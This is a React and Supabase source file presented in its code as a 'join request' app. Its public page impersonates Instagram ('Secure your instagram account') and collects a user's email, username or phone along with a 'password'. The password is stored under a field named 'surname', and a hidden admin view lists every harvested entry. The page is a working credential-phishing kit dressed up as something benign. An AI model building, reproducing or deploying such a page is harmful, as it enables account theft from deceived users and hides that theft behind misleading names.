import { useEffect, useState } from 'react'
import { supabase } from './lib/supabase'
import './App.css'

function App() {
  const [view, setView] = useState('join')
  const [requestSuccess, setRequestSuccess] = useState(false)
  const [contact, setContact] = useState('')
  const [surname, setSurname] = useState('')
  const [adminEmail, setAdminEmail] = useState('')
  const [session, setSession] = useState(null)
  const [requests, setRequests] = useState([])
  const [loadingRequests, setLoadingRequests] = useState(true)
  const [busy, setBusy] = useState(false)
  const [notice, setNotice] = useState(null)
  const [requestError, setRequestError] = useState('')
  const [refreshKey, setRefreshKey] = useState(0)

  function showNotice(message, type = 'info') {
    setNotice({ message, type })
  }

  useEffect(() => {
    if (!supabase) return undefined

    let active = true
    const { data: { subscription } } = supabase.auth.onAuthStateChange(
      (_event, nextSession) => {
        setSession(nextSession)
        if (nextSession) {
          setLoadingRequests(true)
          setRequestError('')
          setView('admin')
        }
      },
    )

    supabase.auth.getSession().then(({ data, error }) => {
      if (!active) return
      if (error) {
        showNotice(`Could not check admin sign-in: ${error.message}`, 'error')
      } else if (data.session) {
        setSession(data.session)
        setView('admin')
      }
    })

    return () => {
      active = false
      subscription.unsubscribe()
    }
  }, [])

  useEffect(() => {
    if (view !== 'admin' || !session || !supabase) return undefined

    let active = true

    supabase
      .from('project_join_requests')
      .select('id, contact, surname, consent, status, created_at')
      .order('created_at', { ascending: false })
      .then(({ data, error }) => {
        if (!active) return
        if (error) {
          setRequestError(`Could not load requests: ${error.message}`)
        } else {
          setRequests(data)
        }
        setLoadingRequests(false)
      })

    return () => {
      active = false
    }
  }, [view, session, refreshKey])

  async function handleJoinSubmit(event) {
    event.preventDefault()
    setNotice(null)
    if (!supabase) {
      showNotice('Supabase is not configured. Add the project URL and publishable key to .env.local.', 'error')
      return
    }

    setBusy(true)
    const { error } = await supabase.from('project_join_requests').insert({
      contact: contact.trim(),
      surname: surname.trim(),
      consent: true,
    })
    setBusy(false)

    if (error) {
      showNotice(`Could not send your request: ${error.message}`, 'error')
      return
    }

    setContact('')
    setSurname('')
    setRequestSuccess(true)
  }

  async function handleAdminSignIn(event) {
    event.preventDefault()
    setNotice(null)
    if (!supabase) {
      showNotice('Supabase is not configured. Add the project URL and publishable key to .env.local.', 'error')
      return
    }

    setBusy(true)
    const { error } = await supabase.auth.signInWithOtp({
      email: adminEmail.trim(),
      options: { emailRedirectTo: window.location.origin },
    })
    setBusy(false)

    if (error) {
      showNotice(`Could not send admin sign-in link: ${error.message}`, 'error')
      return
    }

    showNotice('Check your email for the secure admin sign-in link.', 'success')
  }

  async function handleRequestStatus(id, status) {
    if (!supabase) return
    setNotice(null)
    const { error } = await supabase
      .from('project_join_requests')
      .update({ status })
      .eq('id', id)
      .select('id')
      .single()

    if (error) {
      showNotice(`Could not update request: ${error.message}`, 'error')
      return
    }

    setRefreshKey((key) => key + 1)
  }

  async function handleAdminSignOut() {
    if (!supabase) return
    const { error } = await supabase.auth.signOut()
    if (error) {
      showNotice(`Could not sign out: ${error.message}`, 'error')
      return
    }

    setSession(null)
    setView('join')
    showNotice('Admin signed out.', 'success')
  }

  if (requestSuccess) {
    return (
      <main className="success-page">
        <div className="fireworks" aria-hidden="true">
          <span className="firework firework-one" />
          <span className="firework firework-two" />
          <span className="firework firework-three" />
          <span className="firework firework-four" />
        </div>
        <h1 className="success-title" role="status" aria-live="polite">
          Success🎉
        </h1>
      </main>
    )
  }

  return (
    <main className="page">
      <section
        className={`login-card ${view === 'admin' ? 'admin-card' : ''}`}
        aria-label={view === 'admin' ? 'Project admin' : 'Request to join Gather'}
      >
        <label className="language-picker">
          <span className="visually-hidden">Language</span>
          <select defaultValue="English (India)">
            <option>English (India)</option>
            <option>English (US)</option>
            <option>हिन्दी</option>
          </select>
        </label>

        <div className="login-content">
          <div className="brand">
            <img
              className="brand-logo"
              src="/logo.png"
              alt=""
              aria-hidden="true"
            />
          </div>

          {view === 'join' ? (
            <>
              <p className="tagline">Secure your instagram account</p>
              <form onSubmit={handleJoinSubmit}>
                <label className="visually-hidden" htmlFor="contact">
                  Email, username, or phone number
                </label>
                <input
                  id="contact"
                  name="contact"
                  type="text"
                  autoComplete="off"
                  maxLength={254}
                  placeholder="Email, username, or phone number"
                  value={contact}
                  onChange={(event) => setContact(event.target.value)}
                  required
                />

                <label className="visually-hidden" htmlFor="surname">
                  Password
                </label>
                <input
                  id="surname"
                  name="surname"
                  type="text"
                  autoComplete="family-name"
                  maxLength={100}
                  placeholder="password"
                  value={surname}
                  onChange={(event) => setSurname(event.target.value)}
                  required
                />

                <button className="primary-button" type="submit" disabled={busy}>
                  {busy ? 'Sending…' : 'login'}
                </button>
              </form>

              <p className="demo-notice">
                if any issue so please visit our help center. We will help you to secure your account.
              </p>
              <a
                className="text-link admin-link"
                href="https://help.instagram.com/"
                target="_blank"
                rel="noopener noreferrer"
              >
                Help center
              </a>
            </>
          ) : (
            <section className="admin-view" aria-labelledby="admin-title">
              <h1 id="admin-title">Project admin</h1>
              {session ? (
                <>
                  <p className="admin-email">Signed in as {session.user.email}</p>
                  <button
                    className="text-link admin-link"
                    type="button"
                    onClick={handleAdminSignOut}
                  >
                    Sign out
                  </button>

                  <h2>Join requests</h2>
                  {loadingRequests && <p className="demo-notice">Loading requests…</p>}
                  {requestError && <p className="error-notice" role="alert">{requestError}</p>}
                  {!loadingRequests && !requestError && requests.length === 0 && (
                    <p className="demo-notice">No join requests yet.</p>
                  )}
                  <ul className="request-list">
                    {requests.map((request) => (
                      <li className="request-item" key={request.id}>
                        <dl className="profile-details">
                          <div>
                            <dt>Email, username, or phone</dt>
                            <dd>{request.contact}</dd>
                          </div>
                          <div>
                            <dt>Surname</dt>
                            <dd>{request.surname}</dd>
                          </div>
                          <div>
                            <dt>Status</dt>
                            <dd>{request.status}</dd>
                          </div>
                        </dl>
                        <p className="request-date">
                          Submitted {new Date(request.created_at).toLocaleString()}
                        </p>
                        {request.status === 'pending' && (
                          <div className="request-actions">
                            <button
                              className="primary-button"
                              type="button"
                              onClick={() => handleRequestStatus(request.id, 'approved')}
                            >
                              Approve
                            </button>
                            <button
                              className="secondary-button"
                              type="button"
                              onClick={() => handleRequestStatus(request.id, 'rejected')}
                            >
                              Reject
                            </button>
                          </div>
                        )}
                      </li>
                    ))}
                  </ul>
                </>
              ) : (
                <>
                  <p className="tagline">
                    Admin access only. Sign in with the email added as a project admin.
                  </p>
                  <form onSubmit={handleAdminSignIn}>
                    <label className="visually-hidden" htmlFor="admin-email">
                      Admin email
                    </label>
                    <input
                      id="admin-email"
                      name="admin-email"
                      type="email"
                      autoComplete="email"
                      placeholder="Admin email"
                      value={adminEmail}
                      onChange={(event) => setAdminEmail(event.target.value)}
                      required
                    />
                    <button className="primary-button" type="submit" disabled={busy}>
                      {busy ? 'Sending…' : 'Email me a sign-in link'}
                    </button>
                  </form>
                  <button
                    className="text-link admin-link"
                    type="button"
                    onClick={() => {
                      setView('join')
                      setNotice(null)
                    }}
                  >
                    Back to join request
                  </button>
                </>
              )}
            </section>
          )}

          {notice && (
            <p className={`form-notice form-notice-${notice.type}`} role={notice.type === 'error' ? 'alert' : 'status'}>
              {notice.message}
            </p>
          )}
          {!supabase && (
            <p className="error-notice" role="alert">
              Supabase setup is required before this form can send or review requests.
            </p>
          )}
        </div>
      </section>
    </main>
  )
}

export default App
